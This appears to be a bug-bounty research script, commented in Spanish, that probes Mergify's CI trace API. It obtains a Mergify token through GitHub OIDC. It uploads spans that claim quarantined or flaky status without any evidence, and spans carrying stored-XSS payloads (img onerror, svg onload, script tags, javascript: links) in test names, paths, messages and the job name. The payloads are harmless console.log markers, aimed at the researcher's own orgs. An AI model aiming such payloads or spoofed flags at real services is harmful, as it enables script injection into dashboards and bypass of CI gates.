"""T3/T4: ¿el server confía en flags de cuarentena/flaky declarados por el cliente? ¿escapa el contenido de CI en el dashboard?

Investigación HackerOne (programa Mergify) sobre orgs propias. Corre en un runner de GitHub Actions, en main.
Payloads T4: solo console.log con marcador, sin exfiltración. El token se enmascara.
"""
import gzip
import os
import secrets
import time

import requests
from opentelemetry.exporter.otlp.proto.common.trace_encoder import encode_spans
from opentelemetry.sdk.resources import Resource
from opentelemetry.sdk.trace import TracerProvider
from opentelemetry.sdk.trace.export import SimpleSpanProcessor
from opentelemetry.sdk.trace.export.in_memory_span_exporter import InMemorySpanExporter

API = "https://api.mergify.com/v1"
UA = "h1-research (HackerOne)"
OWNER, REPO = "h1lab-mrg-a", "mq-test-a"


def exchange() -> str:
    r = requests.get(
        os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=https://api.mergify.com",
        headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]},
        timeout=30,
    )
    idt = r.json()["value"]
    print(f"::add-mask::{idt}")
    r = requests.post(f"{API}/ci/oidc/exchange", json={"id_token": idt}, headers={"User-Agent": UA}, timeout=30)
    print("EXCHANGE", r.status_code, r.text[:200] if r.status_code != 200 else "ok")
    tok = r.json()["token"]
    print(f"::add-mask::{tok}")
    return tok


def upload(tok: str, label: str, cases: list, extra_res: dict | None = None) -> None:
    """cases: lista de (nombre_funcion, atributos_extra_del_span)."""
    exporter = InMemorySpanExporter()
    run_id = secrets.token_hex(8)
    attrs = {
        "test.run.id": run_id,
        "cicd.pipeline.name": "h1-traces",
        "cicd.pipeline.task.name": f"h1-{label}",
        "cicd.provider.name": "github_actions",
        "test.framework": "pytest",
        "telemetry.sdk.language": "python",
        "vcs.ref.head.name": os.environ["GITHUB_REF_NAME"],
        "vcs.ref.head.revision": os.environ["GITHUB_SHA"],
        **(extra_res or {}),
    }
    provider = TracerProvider(resource=Resource(attrs))
    provider.add_span_processor(SimpleSpanProcessor(exporter))
    tracer = provider.get_tracer("pytest-mergify")
    with tracer.start_as_current_span("pytest session", attributes={"test.scope": "session"}):
        for fn, extra in cases:
            filepath = extra.pop("code.filepath", "tests/test_h1.py")
            span_attrs = {
                "test.scope": "case",
                "test.case.name": f"{filepath}::{fn}",
                "code.filepath": filepath,
                "code.function": fn,
                "test.case.result.status": "failed",
                "exception.type": "AssertionError",
                "exception.message": f"h1 research marker {label}",
                **extra,
            }
            with tracer.start_as_current_span(fn, attributes=span_attrs):
                time.sleep(0.02)
    provider.shutdown()
    body = encode_spans(exporter.get_finished_spans()).SerializeToString()
    r = requests.post(
        f"{API}/ci/{OWNER}/repositories/{REPO}/traces",
        data=gzip.compress(body),
        headers={
            "Authorization": f"Bearer {tok}",
            "Content-Type": "application/x-protobuf",
            "Content-Encoding": "gzip",
            "User-Agent": UA,
        },
        timeout=30,
    )
    print(f"UPLOAD [{label}] run={run_id} cases={[c[0] for c in cases]} -> {r.status_code} {r.text[:300]}")
    time.sleep(1)


def main() -> None:
    tok = exchange()
    print(f"INFO branch={os.environ['GITHUB_REF_NAME']} sha={os.environ['GITHUB_SHA']}")
    # T3: flags declarados por el cliente, sin evidencia que los respalde.
    upload(
        tok,
        "T3",
        [
            ("h1_t3_control_fail", {}),
            ("h1_t3_claim_quarantined", {"cicd.test.quarantined": True}),
            ("h1_t3_claim_flaky_failed", {"cicd.test.flaky": True}),
            (
                "h1_t3_claim_flaky_passed",
                {"cicd.test.flaky": True, "test.case.result.status": "passed", "exception.message": ""},
            ),
            (
                "h1_t3_claim_retry_evidence",
                {
                    "cicd.test.flaky": True,
                    "cicd.test.flaky_detection": True,
                    "cicd.test.rerun_count": 3,
                    "cicd.test.attempts.passed": 2,
                    "cicd.test.attempts.failed": 2,
                },
            ),
        ],
    )
    # T4: contenido de CI con HTML/markdown; marcadores inofensivos (console.log).
    upload(
        tok,
        "T4",
        [
            ('h1_t4_name_<img src=x onerror=console.log("h1xss-name")>', {}),
            ("h1_t4_path", {"code.filepath": 'tests/<svg onload=console.log("h1xss-path")>.py'}),
            (
                "h1_t4_msg",
                {
                    "exception.message": '**h1md** <img src=x onerror=console.log("h1xss-msg")> '
                    '[h1link](javascript:console.log("h1xss-md"))',
                    "exception.stacktrace": 'Traceback\n<script>console.log("h1xss-trace")</script>\n'
                    "\x1b[31mh1ansi\x1b[0m <a href=javascript:console.log(1)>h1a</a>",
                },
            ),
        ],
        {"cicd.pipeline.task.name": 'h1-T4-job-<img src=x onerror=console.log("h1xss-job")>'},
    )
    print("FIN")


if __name__ == "__main__":
    main()
